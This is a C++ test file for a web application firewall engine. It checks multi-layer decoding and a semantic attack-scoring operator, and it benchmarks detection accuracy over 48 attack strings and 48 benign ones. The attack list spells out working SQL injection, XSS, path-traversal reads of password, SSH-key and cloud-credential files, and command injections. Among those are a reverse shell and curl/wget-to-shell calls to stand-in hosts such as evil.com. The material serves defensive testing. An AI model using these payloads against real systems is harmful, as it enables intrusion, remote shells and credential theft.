/**
 * Copyright (c) 2024-2026 Stone Rhino and contributors.
 *
 * MIT License (http://opensource.org/licenses/MIT)
 *
 * Permission is hereby granted, free of charge, to any person obtaining a copy of this software and
 * associated documentation files (the "Software"), to deal in the Software without restriction,
 * including without limitation the rights to use, copy, modify, merge, publish, distribute,
 * sublicense, and/or sell copies of the Software, and to permit persons to whom the Software is
 * furnished to do so, subject to the following conditions:
 *
 * The above copyright notice and this permission notice shall be included in all copies or
 * substantial portions of the Software.
 *
 * THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR IMPLIED, INCLUDING BUT
 * NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY, FITNESS FOR A PARTICULAR PURPOSE AND
 * NONINFRINGEMENT. IN NO EVENT SHALL THE AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM,
 * DAMAGES OR OTHER LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
 * OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE SOFTWARE.
 */
#include <iomanip>
#include <iostream>
#include <string>
#include <string_view>
#include <vector>

#include <gtest/gtest.h>

#include "common/semantic_scorer.h"
#include "engine.h"
#include "operator/semantic_score.h"
#include "transformation/auto_decode.h"

namespace Wge {
namespace TriangleAccuracyBench {

// ============================================================================
// 1. Unit & End-to-End SecLang++ Integration Tests for t:autoDecode & @semanticScore
// ============================================================================

TEST(TriangleAccuracySecLangTest, AutoDecodeTransformEndToEndInSecRule) {
  const std::string directive = R"SECLANG(
    SecRuleEngine On
    SecRule ARGS:q "@contains <script>alert(1)</script>" \
      "id:31001,phase:1,pass,t:none,t:autoDecode,setvar:tx.xss_decoded=1"
    SecRule ARGS:p "@contains ../../etc/passwd" \
      "id:31002,phase:1,pass,t:none,t:autoDecode,setvar:tx.lfi_decoded=1"
  )SECLANG";

  Engine engine(spdlog::level::off);
  auto res = engine.load(directive);
  ASSERT_TRUE(res.has_value()) << res.error();
  engine.init();

  // Multi-layer encoded XSS: URL -> HTML entity -> raw <script>alert(1)</script>
  {
    auto tx = engine.makeTransaction();
    const std::string uri = "/search?q=%2526%2523x3c%253Bscript%2526gt%253Balert(1)%2526lt%253B%252Fscript%2526gt%253B";
    tx->processUri(uri, "GET", "1.1");
    tx->processRequestHeaders(nullptr, nullptr, 0);
    EXPECT_TRUE(tx->hasVariable("", "xss_decoded"));
    EXPECT_FALSE(tx->hasVariable("", "lfi_decoded"));
  }

  // Triple-layer URL + NUL-byte obfuscated path traversal
  {
    auto tx = engine.makeTransaction();
    const std::string uri = "/dl?p=%252e%252e%252f%252e%252e%252fetc%2500%252fpasswd";
    tx->processUri(uri, "GET", "1.1");
    tx->processRequestHeaders(nullptr, nullptr, 0);
    EXPECT_TRUE(tx->hasVariable("", "lfi_decoded"));
    EXPECT_FALSE(tx->hasVariable("", "xss_decoded"));
  }

  // Plain benign request hits zero-alloc fast path and triggers neither rule
  {
    auto tx = engine.makeTransaction();
    const std::string uri = "/search?q=hello_world&p=readme.md";
    tx->processUri(uri, "GET", "1.1");
    tx->processRequestHeaders(nullptr, nullptr, 0);
    EXPECT_FALSE(tx->hasVariable("", "xss_decoded"));
    EXPECT_FALSE(tx->hasVariable("", "lfi_decoded"));
  }
}

TEST(TriangleAccuracySecLangTest, SemanticScoreOperatorCaptureChainAndNegation) {
  const std::string directive = R"SECLANG(
    SecRuleEngine On
    SecRule ARGS:q "@semanticScore sqli:75" \
      "id:32001,phase:1,pass,t:none,capture,setvar:tx.sqli_hit=1,setvar:'tx.sqli_cap=%{TX.0}'"
    SecRule ARGS:q "@semanticScore xss:75" \
      "id:32002,phase:1,pass,t:none,capture,setvar:tx.xss_hit=1,setvar:'tx.xss_cap=%{TX.0}'"
    SecRule ARGS:q "@semanticScore cmdi:75" \
      "id:32003,phase:1,pass,t:none,capture,setvar:tx.cmdi_hit=1"
    SecRule ARGS:q "@semanticScore lfi:75" \
      "id:32004,phase:1,pass,t:none,capture,setvar:tx.lfi_hit=1"
    SecRule ARGS:q "!@semanticScore any:70" \
      "id:32005,phase:1,pass,t:none,setvar:tx.clean_pass=1"
    SecRule ARGS:q "@semanticScore any" \
      "id:32006,phase:1,pass,t:none,chain"
      SecRule REQUEST_METHOD "@streq GET" \
        "t:none,setvar:tx.chained_any_hit=1"
  )SECLANG";

  Engine engine(spdlog::level::off);
  auto res = engine.load(directive);
  ASSERT_TRUE(res.has_value()) << res.error();
  engine.init();

  // SQLi attack matches sqli:75 + chained any (default threshold 70), captures explainable evidence
  {
    auto tx = engine.makeTransaction();
    const std::string uri = "/api?q=%27%20UNION%20SELECT%20password%20FROM%20users--";
    tx->processUri(uri, "GET", "1.1");
    tx->processRequestHeaders(nullptr, nullptr, 0);
    EXPECT_TRUE(tx->hasVariable("", "sqli_hit"));
    EXPECT_FALSE(tx->hasVariable("", "xss_hit"));
    EXPECT_FALSE(tx->hasVariable("", "clean_pass"));
    EXPECT_TRUE(tx->hasVariable("", "chained_any_hit"));
    const auto& cap = tx->getVariable("", "sqli_cap");
    ASSERT_TRUE(IS_STRING_VIEW_VARIANT(cap));
    EXPECT_TRUE(std::get<std::string_view>(cap).starts_with("sqli:"));
  }

  // XSS multi-layer encoded attack matches xss:75 with capture
  {
    auto tx = engine.makeTransaction();
    const std::string uri = "/api?q=%253Cimg%2520src%253Dx%2520onerror%253Dalert(1)%253E";
    tx->processUri(uri, "GET", "1.1");
    tx->processRequestHeaders(nullptr, nullptr, 0);
    EXPECT_TRUE(tx->hasVariable("", "xss_hit"));
    EXPECT_FALSE(tx->hasVariable("", "sqli_hit"));
    EXPECT_FALSE(tx->hasVariable("", "clean_pass"));
    EXPECT_TRUE(tx->hasVariable("", "chained_any_hit"));
    const auto& cap = tx->getVariable("", "xss_cap");
    ASSERT_TRUE(IS_STRING_VIEW_VARIANT(cap));
    EXPECT_TRUE(std::get<std::string_view>(cap).starts_with("xss:"));
  }

  // Benign English prose triggers ONLY negated rule !@semanticScore any:70
  {
    auto tx = engine.makeTransaction();
    const std::string uri = "/api?q=Please+select+a+plan+from+the+menu";
    tx->processUri(uri, "GET", "1.1");
    tx->processRequestHeaders(nullptr, nullptr, 0);
    EXPECT_FALSE(tx->hasVariable("", "sqli_hit"));
    EXPECT_FALSE(tx->hasVariable("", "xss_hit"));
    EXPECT_FALSE(tx->hasVariable("", "cmdi_hit"));
    EXPECT_FALSE(tx->hasVariable("", "lfi_hit"));
    EXPECT_FALSE(tx->hasVariable("", "chained_any_hit"));
    EXPECT_TRUE(tx->hasVariable("", "clean_pass"));
  }
}

TEST(TriangleAccuracySecLangTest, SemanticScoreSpecParsingEdgeCases) {
  auto s1 = Operator::SemanticScore::parseSpec("sqli:80");
  EXPECT_TRUE(s1.valid_);
  EXPECT_EQ(s1.target_, Operator::SemanticScore::TargetCategory::Sqli);
  EXPECT_EQ(s1.threshold_, 80u);

  auto s2 = Operator::SemanticScore::parseSpec("xss");
  EXPECT_TRUE(s2.valid_);
  EXPECT_EQ(s2.target_, Operator::SemanticScore::TargetCategory::Xss);
  EXPECT_EQ(s2.threshold_, 70u);

  auto s3 = Operator::SemanticScore::parseSpec(" \"cmdi:75\" ");
  EXPECT_TRUE(s3.valid_);
  EXPECT_EQ(s3.target_, Operator::SemanticScore::TargetCategory::CmdInjection);
  EXPECT_EQ(s3.threshold_, 75u);

  auto s4 = Operator::SemanticScore::parseSpec("lfi:150");
  EXPECT_TRUE(s4.valid_);
  EXPECT_EQ(s4.target_, Operator::SemanticScore::TargetCategory::PathTraversal);
  EXPECT_EQ(s4.threshold_, 100u);

  auto s5 = Operator::SemanticScore::parseSpec("85");
  EXPECT_TRUE(s5.valid_);
  EXPECT_EQ(s5.target_, Operator::SemanticScore::TargetCategory::Any);
  EXPECT_EQ(s5.threshold_, 85u);

  auto s6 = Operator::SemanticScore::parseSpec("bogus:70");
  EXPECT_FALSE(s6.valid_);
}

// ============================================================================
// 2. Quantitative Accuracy Benchmark Suite (48 Attacks + 48 Benign Inputs)
// ============================================================================

TEST(TriangleAccuracyBenchTest, QuantitativeTprFprEvaluation) {
  struct AttackCase {
    std::string_view label;
    std::string_view payload;
    Common::ThreatCategory expected_category;
  };

  // 48 curated red-team & obfuscated attack vectors across SQLi, XSS, CMDi, and LFI.
  const std::vector<AttackCase> attacks = {
      // --- SQL Injection (12) ---
      {"sqli_union_basic", "' UNION SELECT password FROM users--", Common::ThreatCategory::Sqli},
      {"sqli_union_all_comment", "1' UNION/**/ALL/**/SELECT table_name FROM information_schema.tables--",
       Common::ThreatCategory::Sqli},
      {"sqli_tautology_str", "admin' OR '1'='1", Common::ThreatCategory::Sqli},
      {"sqli_tautology_num", "1 OR 1=1--", Common::ThreatCategory::Sqli},
      {"sqli_stacked_drop", "1; DROP TABLE users--", Common::ThreatCategory::Sqli},
      {"sqli_sleep_blind", "1' AND SLEEP(5)--", Common::ThreatCategory::Sqli},
      {"sqli_pg_sleep", "'; SELECT pg_sleep(5)--", Common::ThreatCategory::Sqli},
      {"sqli_waitfor", "1'; WAITFOR DELAY '0:0:5'--", Common::ThreatCategory::Sqli},
      {"sqli_extractvalue", "1' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--",
       Common::ThreatCategory::Sqli},
      {"sqli_mysql_ver_comment", "1' /*!50000UNION*/ /*!50000SELECT*/ 1,2,3--",
       Common::ThreatCategory::Sqli},
      {"sqli_double_url", "%2527%2520UNION%2520SELECT%2520password%2520FROM%2520users--",
       Common::ThreatCategory::Sqli},
      {"sqli_outfile", "' UNION SELECT '<?php system($_GET[c]);?>' INTO OUTFILE '/var/www/s.php'--",
       Common::ThreatCategory::Sqli},

      // --- Cross-Site Scripting (12) ---
      {"xss_img_onerror", "<img src=x onerror=alert(1)>", Common::ThreatCategory::Xss},
      {"xss_script_cookie", "<script>alert(document.cookie)</script>", Common::ThreatCategory::Xss},
      {"xss_svg_onload", "\"><svg/onload=confirm(1)>", Common::ThreatCategory::Xss},
      {"xss_iframe_js", "<iframe src=\"javascript:alert(1)\"></iframe>", Common::ThreatCategory::Xss},
      {"xss_js_tab_scheme", "java\tscript:alert(1)", Common::ThreatCategory::Xss},
      {"xss_details_ontoggle", "<details open ontoggle=prompt(1)>", Common::ThreatCategory::Xss},
      {"xss_body_onload", "<body onload=eval(atob('YWxlcnQoMSk='))>", Common::ThreatCategory::Xss},
      {"xss_double_url", "%253Cimg%2520src%253Dx%2520onerror%253Dalert(1)%253E",
       Common::ThreatCategory::Xss},
      {"xss_html_entity", "&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e;",
       Common::ThreatCategory::Xss},
      {"xss_fullwidth_iis", "%uff1cscript%uff1ealert(1)%uff1c/script%uff1e",
       Common::ThreatCategory::Xss},
      {"xss_js_escape", R"(\x3cscript\x3ealert(document.domain)\x3c/script\x3e)",
       Common::ThreatCategory::Xss},
      {"xss_backtick_sink", "<svg onload=alert`1`>", Common::ThreatCategory::Xss},

      // --- OS Command Injection (12) ---
      {"cmdi_cat_pipe_nc", "; cat /etc/passwd | nc 10.0.0.1 4444",
       Common::ThreatCategory::CmdInjection},
      {"cmdi_subshell_whoami", "$(whoami)", Common::ThreatCategory::CmdInjection},
      {"cmdi_backtick_shadow", "`cat /etc/shadow`", Common::ThreatCategory::CmdInjection},
      {"cmdi_bash_revshell", "127.0.0.1 && /bin/bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
       Common::ThreatCategory::CmdInjection},
      {"cmdi_ifs_curl_sh", "foo;curl${IFS}http://evil.com/p.sh|sh",
       Common::ThreatCategory::CmdInjection},
      {"cmdi_or_id", "127.0.0.1 || id; uname -a", Common::ThreatCategory::CmdInjection},
      {"cmdi_newline_cat", "normal\ncat /etc/passwd", Common::ThreatCategory::CmdInjection},
      {"cmdi_wget_pipe_bash", "; wget -qO- http://evil.example/x | bash",
       Common::ThreatCategory::CmdInjection},
      {"cmdi_base64_decode", "; echo aWQ= | base64 -d | sh", Common::ThreatCategory::CmdInjection},
      {"cmdi_python_exec", "| python3 -c 'import os;os.system(\"/bin/sh\")'",
       Common::ThreatCategory::CmdInjection},
      {"cmdi_powershell_enc", "& powershell -enc SQBFAFgA", Common::ThreatCategory::CmdInjection},
      {"cmdi_double_url_semi", "%253B%2520cat%2520/etc/passwd%2520%257C%2520nc%25201.2.3.4%252099",
       Common::ThreatCategory::CmdInjection},

      // --- Path Traversal / LFI (12) ---
      {"lfi_url_etc_passwd", "..%2f..%2fetc/passwd", Common::ThreatCategory::PathTraversal},
      {"lfi_double_url", "%252e%252e%252f%252e%252e%252fetc%252fpasswd",
       Common::ThreatCategory::PathTraversal},
      {"lfi_win_backslash", R"(..\..\windows\win.ini)", Common::ThreatCategory::PathTraversal},
      {"lfi_overlong_utf8", "..%c0%af..%c0%afetc/passwd", Common::ThreatCategory::PathTraversal},
      {"lfi_php_filter", "php://filter/convert.base64-encode/resource=index.php",
       Common::ThreatCategory::PathTraversal},
      {"lfi_null_byte", "../../etc/passwd%00.png", Common::ThreatCategory::PathTraversal},
      {"lfi_doubled_strip", "....//....//etc/passwd", Common::ThreatCategory::PathTraversal},
      {"lfi_proc_environ", "../../../proc/self/environ", Common::ThreatCategory::PathTraversal},
      {"lfi_ssh_key", "../../../../root/.ssh/id_rsa", Common::ThreatCategory::PathTraversal},
      {"lfi_aws_creds", "../../../home/app/.aws/credentials",
       Common::ThreatCategory::PathTraversal},
      {"lfi_file_scheme", "file:///etc/passwd", Common::ThreatCategory::PathTraversal},
      {"lfi_iis_unicode", "..%u002f..%u002f..%u002fetc%u002fshadow",
       Common::ThreatCategory::PathTraversal},
  };

  // 48 realistic tricky benign inputs: prose, BI SQL docs, math, code, JSON, AI prompts.
  const std::vector<std::string_view> benign = {
      // --- English prose with SQL/HTML/shell trigger words (12) ---
      "Please select a plan from the menu",
      "Can you update your profile and delete old drafts from the inbox?",
      "Our union representatives will select a spokesperson from the committee.",
      "Hello, my name is O'Brien and I don't like cats.",
      "The cat slept quietly on the mat while we ate dinner.",
      "Please drop by our office tomorrow to pick up your badge.",
      "Insert the batteries before turning the device on.",
      "Order the items by price and group them by color.",
      "Create a clean workspace and alter the lighting if needed.",
      "The ratio is 50% higher & better than last year.",
      "Check docs/guide.md for release 2.0 -- thanks!",
      "We need to find a way to cut costs and rev up adoption.",

      // --- Math, logic, and comparisons (8) ---
      "1 + 1 = 2",
      "a < b and c > d",
      "if x < 10 && y > 5 then return true",
      "0 <= index < length",
      "f(x) = x^2 + 2*x + 1",
      "latency_p99 < 5ms and throughput > 10000",
      "price >= 99.95 or discount == 20%",
      "2 * (3 + 4) = 14",

      // --- C++ / Python / JS / Go / Rust code snippets (12) ---
      "std::vector<int> values = {1, 2, 3};",
      "std::unordered_map<std::string, size_t> counts;",
      "template <typename T> bool less(T a, T b) { return a < b; }",
      "for item in items: print(item.name)",
      "const res = items.filter(x => x.active && x.score > 0);",
      "func main() { fmt.Println(\"hello world\") }",
      "let mut buf: Vec<u8> = Vec::with_capacity(64);",
      "SELECT_MODE = os.environ.get('APP_MODE', 'prod')",
      "if (user.role === 'admin' || user.role === 'editor') { allow(); }",
      "return Math.max(0, Math.min(100, value));",
      "def parse_header(line: str) -> tuple[str, str]:",
      "git commit -m 'refactor: clean up helper functions'",

      // --- JSON / API payloads & URLs (8) ---
      R"({"user":"alice","role":"engineer","active":true,"score":98.5})",
      R"({"query":"best coffee shops near downtown","page":1,"limit":20})",
      R"({"title":"Q3 Revenue Report","tags":["finance","summary","2026"]})",
      R"({"message":"Order #4821 shipped via UPS","eta":"2026-12-10"})",
      "https://docs.example.com/v2/api/reference?section=auth&lang=en",
      "application/json; charset=utf-8",
      "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
      "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.sig",

      // --- AI / LLM coding & documentation prompts (8) ---
      "Write a short tutorial explaining how SELECT and FROM work in relational databases.",
      "How does alert() work in JavaScript browsers during debugging?",
      "Summarize the differences between HTTP/1.1 and HTTP/2 multiplexing.",
      "Explain why using parameterized queries prevents SQL injection.",
      "Help me refactor this C++ template class to avoid unnecessary copies.",
      "Draft an email to the team announcing our Friday maintenance window.",
      "Compare Redis LRU eviction policies with LFU for caching user sessions.",
      "What does the grep flag -n do when searching log files on Linux?",
  };

  ASSERT_GE(attacks.size(), 40u);
  ASSERT_GE(benign.size(), 40u);

  const std::string directive = R"SECLANG(
    SecRuleEngine On
    SecRequestBodyAccess On
    SecRule REQUEST_BODY "@semanticScore any:70" \
      "id:33001,phase:2,pass,t:none,setvar:tx.detected=1"
  )SECLANG";

  Engine engine(spdlog::level::off);
  auto load_res = engine.load(directive);
  ASSERT_TRUE(load_res.has_value()) << load_res.error();
  engine.init();

  size_t tp = 0;
  for (const auto& ac : attacks) {
    auto tx = engine.makeTransaction();
    tx->processUri("/eval", "POST", "1.1");
    tx->processRequestHeaders(nullptr, nullptr, 0);
    const std::string body(ac.payload);
    tx->processRequestBody(body);
    if (tx->hasVariable("", "detected")) {
      ++tp;
    } else {
      auto score_res = Common::SemanticScorer::score(ac.payload);
      std::cout << "[ACCURACY_FN] " << ac.label << " score=" << int(score_res.max_score)
                << std::endl;
    }
  }

  size_t fp = 0;
  for (std::string_view sample : benign) {
    auto tx = engine.makeTransaction();
    tx->processUri("/eval", "POST", "1.1");
    tx->processRequestHeaders(nullptr, nullptr, 0);
    const std::string body(sample);
    tx->processRequestBody(body);
    if (tx->hasVariable("", "detected")) {
      ++fp;
      auto score_res = Common::SemanticScorer::score(sample);
      std::cout << "[ACCURACY_FP] score=" << int(score_res.max_score) << " sample=" << sample
                << std::endl;
    }
  }

  const double tpr = 100.0 * static_cast<double>(tp) / static_cast<double>(attacks.size());
  const double fpr = 100.0 * static_cast<double>(fp) / static_cast<double>(benign.size());

  std::cout << std::fixed << std::setprecision(1) << "[ACCURACY_METRICS] TPR=" << tpr << "% ("
            << tp << "/" << attacks.size() << ") FPR=" << fpr << "% (" << fp << "/"
            << benign.size() << ")" << std::endl;

  EXPECT_GE(tpr, 95.0);
  EXPECT_LE(fpr, 5.0);
}

} // namespace TriangleAccuracyBench
} // namespace Wge
